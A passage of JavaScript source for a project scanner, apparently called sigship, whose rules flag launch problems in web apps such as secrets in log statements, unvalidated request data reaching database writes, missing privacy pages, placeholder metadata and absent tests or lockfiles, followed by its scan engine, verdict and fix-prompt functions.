      const privateNet = /\b(?:localhost|127\.0\.0\.1|0\.0\.0\.0|192\.168\.\d|10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d)|\.internal\b/i;
      const out = [];
      for (const f of files) {
        if (NOT_SHIPPED.test(f.path) || !(CODE.test(f.path) || config.test(f.path))) continue;
        const text = CODE.test(f.path) ? codeOf(f) : f.text;
        const bearerOnly = tokenAuth.test(text) && !ambient.test(text) && !privateNet.test(text);
        for (const [regex, detail] of patterns) {
          if (bearerOnly && detail === 'The allowed origin is *.') continue;
          for (const hit of findAll(f, regex, text)) {
            // The header set on a browser fetch request does nothing, so it is not a server setting.
            const before = text.slice(Math.max(0, hit.match.index - 240), hit.match.index);
            if (/\bfetch\(/.test(before) && !/new Response\(|NextResponse|res\.(?:set|setHeader|header)\(/.test(before)) continue;
            // Echoing the origin back is fine after it was checked against an allowlist.
            const lineText = text.slice(text.lastIndexOf('\n', hit.match.index) + 1, text.indexOf('\n', hit.match.index) >>> 0);
            if (/echoed/.test(detail) && /\.includes\(|\.has\(|indexOf\(|allow(?:ed|list)|whitelist/i.test(lineText + before.slice(-120))) continue;
            out.push({ file: hit.file, line: hit.line, detail });
          }
        }
      }
      return out;
    },
  },
  {
    id: 'secret-in-logs',
    severity: 3,
    title: 'A secret may be going to your logs',
    forecast: 'Passwords or tokens end up in a log service that more people can read than your database.',
    fix: 'Remove this log line, or log only that the action happened.',
    run({ files }) {
      // A name holds a secret when it ends in one: password, accessToken, OPENAI_API_KEY, stripeSecretKey.
      // tokenCount, secretSanta and hasPassword do not: the last word is not the secret, or it is a yes/no.
      const words = (name) => name.replace(/([a-z0-9])([A-Z])/g, '$1 $2').replace(/_/g, ' ').toLowerCase().trim().split(/\s+/);
      const isSecretName = (name) => {
        const w = words(name);
        const last = w[w.length - 1];
        const pair = w.slice(-2).join(' ');
        if (/^(?:has|is|should|can|show|needs|min|max)$/.test(w[0]) && w.length > 1) return false;
        if (/^(?:push|fcm|apns|device|expo|registration) token$/.test(w.slice(-2).join(' '))) return false;
        return /^(?:password|passwd|token|secret|credentials?|apikey)$/.test(last) || /^(?:api key|private key|secret key|access key)$/.test(pair);
      };
      const sensitive = { test: (code) => [...code.matchAll(/[A-Za-z_$][\w$]*/g)].some((m) => isSecretName(m[0])) };
      // Uses that do not print the value: its length, a slice, a yes/no, or a masked form.
      const harmless = /(?:password|passwd|token|secret|key|credentials?)\s*(?:\.length|\.slice\(|\.substring\(|\?|!==|===|!=|==)|(?:mask|redact|hash)\w*\(|Boolean\(|!!/i;
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        const calls = /\.py$/.test(f.path) ? /\bprint\(([^\n]*)\)/ : /\b(?:console|logger|log)\.(?:log|info|debug|warn|error)\(([^\n]*)\)/;
        for (const hit of findAll(f, calls, text)) {
          const arg = hit.match[1];
          // Keep only code: drop quoted strings, and template text outside ${…}.
          const code = arg.replace(/'[^']*'|"[^"]*"/g, '').replace(/`([^`]*)`/g, (m, body) => [...body.matchAll(/\$\{([^}]*)\}/g)].map((x) => x[1]).join(' '));
          const leaksEnv = /\bprocess\.env\s*[,)]|\bprocess\.env\s*$/.test(code.trim());
          const leaksBody = /\b(?:req|request)\.body\b/.test(code) && /password/i.test(text);
          // A push or device token addresses a phone for notifications; it is not a credential.
          const names = [...code.matchAll(/[A-Za-z_$][\w$]*/g)].map((m) => m[0]).filter(isSecretName);
          const pushOnly = names.length > 0 && names.every((n) => /^token$/i.test(n)) && /\b(?:push|fcm|apns|device|registration)\b/i.test(arg);
          if (leaksEnv || leaksBody || (sensitive.test(code) && !harmless.test(code) && !pushOnly)) {
            out.push({ file: hit.file, line: hit.line, detail: 'A sensitive value appears in a log statement.' });
          }
        }
      }
      return out;
    },
  },
  {
    id: 'api-input-unchecked',
    severity: 3,
    title: 'Your API saves request data without checking it',
    forecast: 'A request with a missing, huge or wrongly typed field goes straight into your database, breaks pages for other users and fills your storage.',
    fix: 'Check the body with a schema (zod or valibot, for example) before you use it: required fields, types and maximum lengths. Reject anything else with a 400.',
    run({ files, deps }) {
      const depsOf = depsFinder(files, deps);
      const byPath = indexByPath(files);
      const reads = /\b(?:req|request|c\.req)\.(?:json|formData|parseBody)\(\s*\)|\breq\.body\b|JSON\.parse\(\s*event\.body\s*\)/;
      // Writes to a database: Supabase, Drizzle and Knex, Prisma, MongoDB and Mongoose, Firestore, and SQL text.
      const writes = new RegExp(
        [
          String.raw`\.from\(\s*['"\`][\w.-]+['"\`]\s*\)\s*\.(?:insert|update|upsert)\s*\(`,
          String.raw`\b(?:db|tx|trx|knex)\s*\.\s*(?:insert|update)\s*\(`,
          String.raw`\.(?:create|createMany|update|updateMany|upsert)\s*\(\s*\{[\s\S]{0,200}?\bdata\s*[:,}]`,
          String.raw`\.collection\([^)]*\)\s*\.(?:insertOne|insertMany|updateOne|updateMany|replaceOne|add)\s*\(`,
          String.raw`\.doc\([^)]*\)\s*\.(?:set|update)\s*\(`,
          String.raw`\b(?!(?:Object|Reflect|Array|Promise|Date|Math|JSON|Buffer|URL|Response|Request|Error|Map|Set|Symbol|Number|String|Boolean|Intl)\b)[A-Z]\w*\.(?:create|insertMany|findByIdAndUpdate|findOneAndUpdate|updateOne)\s*\(`,
          String.raw`\b(?:INSERT\s+INTO|UPDATE\s+[\w."]+\s+SET)\b`,
        ].join('|'),
      );
      // A schema library, a validate() helper, typeof checks, length limits, or a signed payload (webhooks).
      const checks = new RegExp(
        [
          String.raw`\bz\.\w+\(|\bv\.(?:object|string|parse)\(`,
          String.raw`from\s*['"](?:zod(?:\/[\w-]+)?|valibot|yup|joi|@hapi\/joi|ajv|superstruct|class-validator|@sinclair\/typebox|arktype|express-validator|@vinejs\/vine|io-ts|runtypes|effect|@effect\/schema|@hono\/zod-validator|@hono\/valibot-validator)['"]`,
          String.raw`\.safeParse(?:Async)?\(|\.parse(?:Async)?\(\s*(?:await\s+)?(?:req|request|body|data|input|json|payload|raw)\b|\bvalidate\w*\(|\bvalidationResult\(|\bcheckSchema\(|\b[zv]Validator\(`,
          String.raw`typeof\s+[\w.?]+\s*!==?\s*['"](?:string|number|boolean|object)['"]|\.length\s*>=?\s*\d{2,}|\.(?:slice|substring)\(\s*0\s*,\s*\d+\s*\)|\bschema\s*:\s*\{\s*body\b`,
          String.raw`constructEvent(?:Async)?\(|\.verify\(|timingSafeEqual|createHmac`,
        ].join('|'),
      );
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path) || /\.py$/.test(f.path) || !isServerFile(f, depsOf(f.path))) continue;
        // Webhook endpoints are judged by the webhook checks: they need a signature check more than a schema.
        if (/webhook/i.test(f.path)) continue;
        const text = codeOf(f);
        if (!reads.test(text) || !writes.test(text)) continue;
        // The write has to carry something the request sent, not only values the server made up.
        const names = requestNames(text);
        const carries = findAll(f, writes, text).some((w) => {
          const stretch = text.slice(w.match.index, w.match.index + 400).split(/;\s*\n|\n\s*\n/)[0];
          return /\breq\.body\b|\b(?:req|request|c\.req)\.(?:json|formData|parseBody)\(/.test(stretch) || [...names].some((n) => new RegExp(`\\b${n}\\b`).test(stretch));
        });
        if (!carries) continue;
        if (checks.test(text) || importedFiles(f, byPath).some((g) => checks.test(codeOf(g)))) continue;
        out.push({ file: f.path, line: firstLine(f, reads, text), detail: 'Request data reaches a database write with no schema or type check in this file.' });
      }
      return out;
    },
  },
  {
    id: 'no-privacy-policy',
    severity: 3,
    title: 'You collect personal data with no privacy policy',
    forecast: 'App stores reject the app, payment providers ask for the page, and a user in the EU or California has a complaint you cannot answer.',
    fix: 'Add a /privacy page that says what you collect, why, who processes it (your database, email and analytics providers) and how to delete an account. Link it from the footer and the sign-up form.',
    run({ files, pkg, paths }) {
      const shipped = files.filter((f) => !NOT_SHIPPED.test(f.path) && (CODE.test(f.path) || /\.html?$/i.test(f.path)));
      // Signs that the app collects personal data: a login or analytics package the app ships (not a dev tool),
      // sign-up code, an email field or a tracking tag.
      const shippedDeps = [pkg, ...subPackages(files).map((p) => p.json)].flatMap((json) => Object.keys(json?.dependencies ?? {}));
      const collectsByPackage = shippedDeps.some((d) => /^@clerk\/(?!testing)|^next-auth$|^better-auth$|^@auth\/|^auth0|^@auth0\/|^@vercel\/analytics$|^posthog|^mixpanel|^@amplitude\/|^react-ga4?$|^@next\/third-parties$|^@segment\//.test(d));
      const collectsInCode = shipped.find((f) => /\.signUp\(|signInWithPassword\(|signInWithOtp\(|signInWithOAuth\(|createUserWithEmailAndPassword\(|signInWithPopup\(|type=\{?["']email["']\}?|googletagmanager\.com|\bgtag\(|\bfbq\(|posthog\.init\(|mixpanel\.init\(/.test(codeOf(f)));
      if (!collectsByPackage && !collectsInCode) return [];
      // A privacy page, file or link anywhere in the project counts, even one written by hand in plain HTML.
      const mentions = paths.some((p) => /privacy/i.test(p) && !/node_modules/.test(p)) || files.some((f) => !NOT_SHIPPED.test(f.path) && !/(^|\/)package(-lock)?\.json$|\.lock$|lock\.yaml$/.test(f.path) && /privacy/i.test(f.text));
      if (mentions) return [];
      const where = paths.includes('package.json') ? 'package.json' : collectsInCode?.path ?? shipped[0]?.path ?? 'package.json';
      return [{ file: where, line: 1, detail: 'Sign-up, an email field or analytics was found, and no page, file or link mentions privacy.' }];
    },
  },
  {
    id: 'placeholder-metadata',
    severity: 3,
    title: 'Your app still has the builder\'s placeholder title or preview',
    forecast: 'When you share the link on launch day, the browser tab and the link preview show "Vite + React + TS", "v0 App" or the builder\'s own picture instead of your product.',
    fix: 'Set your own title, description and og:image in index.html (or the metadata export in app/layout.tsx), and replace the default favicon.',
    run({ files }) {
      const where = /(^|\/)(public\/)?index\.html$|(^|\/)(src\/)?app\/layout\.(t|j)sx?$|(^|\/)pages\/_document\.(t|j)sx?$/;
      const defaults = [
        ['the page title', /<title>\s*(?:Vite \+ [\w ]+?(?: \+ TS)?|Vite App|React App|Lovable(?: Generated Project| App)?|Create Next App|v0 App|My App)\s*<\/title>|\btitle\s*:\s*['"`](?:v0 App|Create Next App|My App|Lovable App)['"`]/i],
        ['the description', /\bdescription\s*:\s*['"`](?:Created with v0|Generated by create next app)['"`]|<meta[^>]+content=["'](?:Lovable Generated Project|Web site created using create-react-app)["']/i],
        ['the link preview, which still credits or shows the builder', /\bgenerator\s*:\s*['"`]v0\.(?:app|dev)['"`]|lovable\.dev\/opengraph-image|content=["']@lovable_dev["']|<meta\s+name=["']author["']\s+content=["']Lovable["']/i],
        ['the favicon, which is the Vite logo', /href=["']\/vite\.svg["']/],
      ];
      const out = [];
      for (const f of files) {
        if (!where.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = CODE.test(f.path) ? codeOf(f) : stripComments(f.text, f.path);
        const left = defaults.map(([what, regex]) => ({ what, hit: findAll(f, regex, text)[0] })).filter((d) => d.hit);
        if (!left.length) continue;
        const list = left.map((d) => d.what);
        const words = list.length === 1 ? list[0] : `${list.slice(0, -1).join(', ')} and ${list[list.length - 1]}`;
        out.push({ file: f.path, line: left[0].hit.line, detail: `Still the template default: ${words}.` });
      }
      return out;
    },
  },
  {
    id: 'build-ignores-errors',
    severity: 3,
    title: 'Your build ships even when the code has type errors',
    forecast: 'A page with a type error passes the build and goes live, because next build was told to skip the TypeScript check.',
    fix: 'Remove typescript.ignoreBuildErrors from next.config, fix the errors next build reports, and keep the check on.',
    run({ files }) {
      const out = [];
      for (const f of files) {
        if (!/(^|\/)next\.config\.(c|m)?(j|t)s$/.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const hit = findAll(f, /\bignoreBuildErrors\s*:\s*true\b/, codeOf(f))[0];
        if (hit) out.push({ file: f.path, line: hit.line, detail: 'typescript.ignoreBuildErrors is true, so next build ships type errors.' });
      }
      return out;
    },
  },
  {
    id: 'no-error-boundary',
    severity: 3,
    title: 'One crash takes down the whole screen',
    forecast: 'A single bad record gives your users a white page, and nobody tells you.',
    fix: 'Add a React error boundary around your routes, or error.tsx in a Next.js app, with a friendly message and a retry.',
    run({ files, pkg, paths }) {
      const usesReact = (json) => Boolean(json?.dependencies?.react || json?.devDependencies?.react);
      // A component library lists React as a peer and only installs it to develop; it is not an app.
      const isApp = (json) => usesReact(json) && !(!json?.dependencies?.react && json?.peerDependencies?.react);
      const errorPage = /(^|\/)(src\/)?app\/(.*\/)?(global-)?error\.(t|j)sx$|(^|\/)pages\/_error\.(t|j)sx$/;
      const boundary = /ErrorBoundary|componentDidCatch|getDerivedStateFromError|errorElement|errorComponent|ErrorComponent/;
      const hasIn = (dir) =>
        paths.some((p) => inDir(dir, p) && errorPage.test(p)) ||
        files.some((f) => inDir(dir, f.path) && CODE.test(f.path) && !NOT_SHIPPED.test(f.path) && boundary.test(codeOf(f)));
      if (usesReact(pkg)) {
        if (!isApp(pkg)) return [];
        return hasIn('') ? [] : [{ file: 'package.json', line: 1, detail: 'No error boundary was found.' }];
      }
      // No React app at the root: each React app in a sub-folder (frontend/, apps/web/) is checked on its own.
      return subPackages(files)
        .filter((p) => isApp(p.json) && !hasIn(p.dir))
        .map((p) => ({ file: p.path, line: 1, detail: `No error boundary was found in ${p.dir}/.` }));
    },
  },
  {
    id: 'no-error-tracking',
    severity: 3,
    title: 'You will hear about errors from your users',
    forecast: 'Your app fails for a week before someone is annoyed enough to email you.',
    fix: 'Add an error tracker such as Sentry on both the client and the server.',
    run({ deps, files, paths }) {
      // The root and every app in a sub-folder count together: a tracker in apps/web covers the project.
      const subs = subPackages(files);
      const names = [...Object.keys(deps), ...subs.flatMap((p) => depNames(p.json))];
      if (!names.some((d) => WEB_FRAMEWORK.test(d))) return [];
      const trackers = /sentry|bugsnag|rollbar|highlight|logrocket|datadog|posthog|newrelic|honeybadger|appsignal|elastic-apm|applicationinsights|toucan|raygun|faro|openreplay/i;
      const cdnScript = files.some((f) => /\.html$/i.test(f.path) && /sentry-cdn\.com|browser\.sentry|js\.sentry/.test(f.text));
      const has = names.some((d) => trackers.test(d)) || cdnScript;
      if (has) return [];
      const where = paths.includes('package.json') || !subs.length ? 'package.json' : (subs.find((p) => depNames(p.json).some((d) => WEB_FRAMEWORK.test(d))) ?? subs[0]).path;
      return [{ file: where, line: 1, detail: 'No error tracking package was found.' }];
    },
  },
  {
    id: 'no-tests',
    severity: 3,
    title: 'Nothing checks that a change did not break login',
    forecast: 'A small fix goes live on Friday and signup is broken until Monday.',
    fix: 'Add one test for each money path: sign up, log in, and pay. Run them on every pull request.',
    run({ paths, pkg, files }) {
      // With no package.json at the root, the apps in sub-folders (apps/api/, frontend/) stand in for it.
      const root = paths.includes('package.json');
      const subs = root ? [] : subPackages(files);
      if (!root && !subs.length) return [];
      const where = root ? 'package.json' : subs[0].path;
      // Test files, not folders: a tests/ folder holding only a README, or e2e/ holding only a config, tests nothing.
      const named = /\.(test|spec|tests|cy)\.[a-z]+$|_test\.(py|ts|js|go|rs)$|(^|\/)test_[^/]*\.py$|(^|\/)tests?\.(c|m)?(j|t)s$/i;
      const inTestDir = /(^|\/)(tests?|e2e|__tests__|cypress)\/(?:.*\/)?[^/]+\.((c|m)?(j|t)sx?|py|rs|go)$/i;
      const tests = paths.filter((p) => !/(^|\/)node_modules\//.test(p) && !/\.config\.[a-z]+$/i.test(p) && (named.test(p) || inTestDir.test(p)));
      // "echo ok", "exit 0", "true" or a lint step pass without testing anything.
      const isNoop = (s) => !s || /no test specified|^(?:echo\b|exit\s+0\b|true$|:$)|^(?:npm|pnpm|yarn|bun)(?:\s+run)?\s+lint\b|^eslint\b/.test(s);
      const live = (root ? [pkg?.scripts?.test] : subs.map((p) => p.json?.scripts?.test)).map((s) => (s ?? '').trim()).filter((s) => !isNoop(s));
      const noop = live.length === 0;
      // vitest and jest find test files by name, so with none they test nothing.
      const needsFiles = !noop && live.every((s) => /\b(?:vitest|jest)\b/.test(s));
      if (!tests.length) {
        if (!noop && !needsFiles) return [];
        return [{ file: where, line: 1, detail: noop ? 'No test files or test script were found.' : 'The test script runs a test runner, but there are no test files.' }];
      }
      // Every test skipped or left as a todo is the same as no test. Only JavaScript tests are read for this.
      if (tests.some((p) => !/\.(c|m)?(j|t)sx?$/.test(p))) return [];
      const loaded = files.filter((f) => tests.includes(f.path));
      // expect(true).toBe(true) is the placeholder some app builders add; it tests nothing.
      const trivial = /expect\(\s*(?:true|false|1|0)\s*\)\s*\.\s*(?:toBe|toEqual|toStrictEqual|toBeTruthy|toBeFalsy)\(\s*(?:true|false|1|0)?\s*\)/;
      // Only a file whose sole assertions are trivial counts as a placeholder; a test with no assertion at all is left alone.
      const placeholder = (t) => trivial.test(t) && !/\bexpect\s*\(|\bassert\b|\.should\b|\brender\(|\bmount\(|\bpage\.|\brequest\(|\bfetch\(/.test(t.replace(new RegExp(trivial.source, 'g'), ''));
      const active = (t) => {
        const live = t.replace(/\b(?:it|test|describe)\.(?:skip|todo)\s*\(/g, '');
        return /\b(?:it|test)\s*\(/.test(live) && !placeholder(live);
      };
      if (loaded.length === tests.length && loaded.every((f) => !active(f.text))) {
        return [{ file: loaded[0].path, line: 1, detail: 'Every test is skipped, marked todo, or only checks that true is true.' }];
      }
      return [];
    },
  },
  {
    id: 'no-lockfile',
    severity: 3,
    title: 'Your deploys are not repeatable',
    forecast: 'A dependency updates itself on the next deploy and production breaks with no code change.',
    fix: 'Commit your lockfile: package-lock.json, pnpm-lock.yaml, yarn.lock or bun.lockb.',
    run({ paths, pkg }) {
      if (!paths.includes('package.json')) return [];
      const lockfile = /(^|\/)(package-lock\.json|npm-shrinkwrap\.json|pnpm-lock\.yaml|yarn\.lock|bun\.lockb?|deno\.lock)$/;
      // A root package.json with its own dependencies needs its own lockfile, not just one in a subfolder.
      const rootDeps = Object.keys(pkg?.dependencies ?? {}).length > 0;
      const has = rootDeps ? paths.some((p) => !p.includes('/') && lockfile.test(p)) : paths.some((p) => lockfile.test(p));
      return has ? [] : [{ file: 'package.json', line: 1, detail: 'No lockfile was found.' }];
    },
  },
];

const RULES_BY_ID = Object.fromEntries(RULES.map((r) => [r.id, r]));


export { RULES, RULES_BY_ID, CODE, SERVER_PATH, NOT_SHIPPED, findAll };

// Same rules as src/scan.js, copied from it at build time: which folders are skipped, which files are read, and how big a file may be.
export const SKIP_DIRS = new Set(["node_modules",".git","dist","build",".next",".nuxt",".output",".vercel",".turbo","coverage","vendor",".venv","__pycache__",".cache"]);
export const TEXT = /\.(c|m)?(j|t)sx?$|\.vue$|\.svelte$|\.astro$|\.py$|\.sql$|\.json$|\.ya?ml$|\.toml$|\.html$|\.md$|\.txt$|\.sh$|\.rules$|\.tf$|\.lock$|\.prisma$|\.(pem|key|p8)$|(^|\/)\.env(\.[a-z]+)*$|(^|\/)(_headers|\.replit|Dockerfile)$/i;
export const MAX_BYTES = 1_000_000;

export const skipped = (path) => path.split('/').some((part) => SKIP_DIRS.has(part));
export const wantsText = (path, size) => TEXT.test(path) && !(size > MAX_BYTES);

// Outside a git repo, a .env file counts as committed unless .gitignore covers it. Same test as the CLI.
export const ignoresEnv = (gitignore) => String(gitignore || '').split('\n').some((l) => /^\s*\/?\.env\*?\s*$|^\s*\*\.env\s*$/.test(l));

// Builds the context every check reads from.
// entries: [{ path, size, text() }] where text() returns the file's text (a string or a promise of one).
// Paths are posix, relative to the project root. Files in skipped folders are dropped, binary and oversized files are listed but not read.
export async function contextFromEntries(entries) {
  const kept = entries.filter((e) => !skipped(e.path));
  const paths = kept.map((e) => e.path);
  const files = [];
  for (const e of kept) {
    if (!wantsText(e.path, e.size)) continue;
    try {
      const text = await e.text();
      if (typeof text === 'string') files.push({ path: e.path, text });
    } catch {
      // A file that cannot be read is not a finding.
    }
  }
  const gitignore = kept.find((e) => e.path === '.gitignore');
  let ignore = false;
  if (gitignore) {
    try { ignore = ignoresEnv(await gitignore.text()); } catch { ignore = false; }
  }
  const tracked = ignore ? paths.filter((p) => !/(^|\/)\.env/.test(p)) : paths;
  return { paths, tracked, files };
}

// The pure engine: the same signature as src/engine.js. Everything after files, tracked and paths is derived when missing.
export function scanFiles({ files, tracked, paths, deps, pkg, sql, usesSupabase, extraRules = [] }) {
  const started = performance.now();
  paths = paths || files.map((f) => f.path);
  tracked = tracked || paths;
  if (pkg === undefined) {
    pkg = null;
    const pkgFile = files.find((f) => f.path === 'package.json');
    if (pkgFile) {
      try { pkg = JSON.parse(pkgFile.text); } catch { pkg = null; }
    }
  }
  deps = deps || { ...pkg?.dependencies, ...pkg?.devDependencies };
  sql = sql || files.filter((f) => /\.sql$/i.test(f.path));
  if (usesSupabase === undefined) {
    usesSupabase = Object.keys(deps).some((d) => d.startsWith('@supabase/')) || paths.some((p) => /(^|\/)supabase\/(migrations|config\.toml)/.test(p));
  }
  const ctx = { paths, tracked, files, sql, pkg, deps, usesSupabase };
  const rules = [...RULES, ...extraRules];
  const findings = rules.flatMap((rule) =>
    rule.run(ctx).map((hit) => ({
      id: rule.id,
      severity: hit.severity ?? rule.severity,
      title: hit.title ?? rule.title,
      forecast: hit.forecast ?? rule.forecast,
      fix: hit.fix ?? rule.fix,
      file: hit.file,
      line: hit.line,
      detail: hit.detail,
    })),
  ).sort((a, b) => a.severity - b.severity || a.file.localeCompare(b.file) || a.line - b.line);
  const counts = { sev1: 0, sev2: 0, sev3: 0 };
  for (const f of findings) counts[`sev${f.severity}`] += 1;
  return { filesRead: files.length, checksRun: rules.length, ms: Math.round(performance.now() - started), counts, findings };
}

export function verdict(result, { strict = false } = {}) {
  const { sev1, sev2, sev3 } = result.counts;
  const blocked = sev1 + sev2 + (strict ? sev3 : 0) > 0;
  return { go: !blocked, label: blocked ? 'NO-GO' : 'GO', exitCode: blocked ? 1 : 0 };
}

// The same text as `npx sigship --prompt` (toPrompt in src/report.js).
export function toPrompt(result, { strict = false } = {}) {
  const blocking = result.findings.filter((f) => f.severity <= (strict ? 3 : 2));
  if (!blocking.length) return 'SIGSHIP found nothing blocking. Nothing to fix.';
  const items = blocking.map((f, i) => `${i + 1}. [SEV-${f.severity}] ${f.title}\n   Where: ${f.file}:${f.line}\n   Fix: ${f.fix}`);
  return [
    'Fix these production problems in order. Change only what each fix needs.',
    'After the fixes, run `npx sigship` again and keep going until it exits 0.',
    'If a fix needs a key rotated or a dashboard changed, stop and tell me what to do.',
    '',
    ...items,
  ].join('\n');
}
